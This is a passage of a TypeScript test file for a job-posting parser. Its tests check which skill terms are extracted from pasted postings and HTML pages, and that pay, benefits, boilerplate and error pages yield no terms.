  assert.ok(terms.includes("Figma"));
  for (const term of terms) assert.doesNotMatch(term, /isn|won|paced|team|associated|targeting|1000/, term);
});

test("pay named early in a paragraph does not end the job", () => {
  const admin = parsePastedPosting(
    "Salesforce Administrator. Competitive salary, pension match and stock options. You will build flows, write SOQL and manage HubSpot. Tableau a plus.",
  ).terms;
  for (const term of ["HubSpot", "Tableau"]) assert.ok(admin.includes(term), `${term} in ${admin.join()}`);
  const cook = parsePastedPosting(
    "Line Cook. $22 an hour, medical and dental, paid time off. You will work the grill, check stock control and follow HACCP. You will also get free meals. ServSafe card.",
  ).terms;
  for (const term of ["HACCP", "stock control"]) assert.ok(cook.includes(term), `${term} in ${cook.join()}`);
  assert.ok(!cook.some((term) => /dental|medical|meals|time off/i.test(term)), cook.join());
});

test("what a job protects people from is no requirement", () => {
  const terms = askedOf(
    "Experience with sensitive reports including Domestic Violence, Suicide, Self Harm, Sex Work, Human Trafficking and Discrimination",
    "Experience of suicide prevention and Zendesk",
  );
  assert.ok(terms.includes("Zendesk"));
  for (const term of terms) assert.doesNotMatch(term, /violence|suicide$|harm|sex|trafficking|discrimination/i);
});

test("words about the vacancy itself are no terms", () => {
  const terms = termsAsked(
    "Fitter",
    "Requirements",
    "A High School Diploma",
    "A Grade Electrician's Licence",
    "Handle end to end invoicing in Xero",
    "Clean record with no disciplinary action, 9 a.m. to 5 p.m. ET",
    "Agile in a busy workshop, eager to learn and continue professional development",
    "ADDITIONAL REQUIREMENTS:",
    "Additional Eligibility Qualifications",
    "Rewards: New Fitter Bonus, Member Referral Bonus",
  );
  for (const term of ["High School Diploma", "A Grade Electrician's Licence", "Xero"]) {
    assert.ok(terms.includes(term), `${term} in ${terms.join()}`);
  }
  for (const term of terms) assert.doesNotMatch(term, /^A High|^end|^ET$|disciplin|agile|continue|requirements|qualifications|bonus/i);
});

test("a page that says it holds no job gives no terms", () => {
  const body = "Our teams: Customer Success, Python, Kubernetes, warehouse stock control";
  for (const title of ["Acme | Page not found", "404 Not Found", "ERROR: The request could not be satisfied", "This job is no longer available"]) {
    const html = `<html><head><title>${title}</title></head><body><p>${body}</p></body></html>`;
    assert.deepEqual(parsePosting({ html, markdown: body }).terms, [], title);
  }
  // A real job may handle such pages.
  const html = "<title>Support Engineer</title><h1>Support Engineer</h1><h2>Requirements</h2><p>Fix 404 Not Found errors in Kubernetes</p>";
  assert.ok(parsePosting({ html }).terms.includes("Kubernetes"));
});

test("the title for sharing is used when the page shows it", () => {
  const page = (shared: string) =>
    `<html><head><title>Acme Night Baker | JobBoard</title><meta property="og:title" content="${shared}"/></head>` +
    "<body><h2>Notice</h2><h1>Night Baker (12 month contract, 30 hours a week)</h1><h2>Requirements</h2><p>HACCP</p></body></html>";
  assert.equal(parsePosting({ html: page("Night Baker (12 month contract, 30 hours a week)") }).title, "Night Baker (12 month contract, 30 hours a week)");
  assert.notEqual(parsePosting({ html: page("JobBoard") }).title, "JobBoard");
});

test("shares as pay and a note about scripts ask for nothing", () => {
  assert.deepEqual(
    askedOf(
      "Stock control",
      "You need to enable JavaScript to view our careers page.",
      "There are two components to compensation for this position: salary and Orchard Restricted Stock Units (RSUs).",
    ),
    ["Stock control"],
  );
});
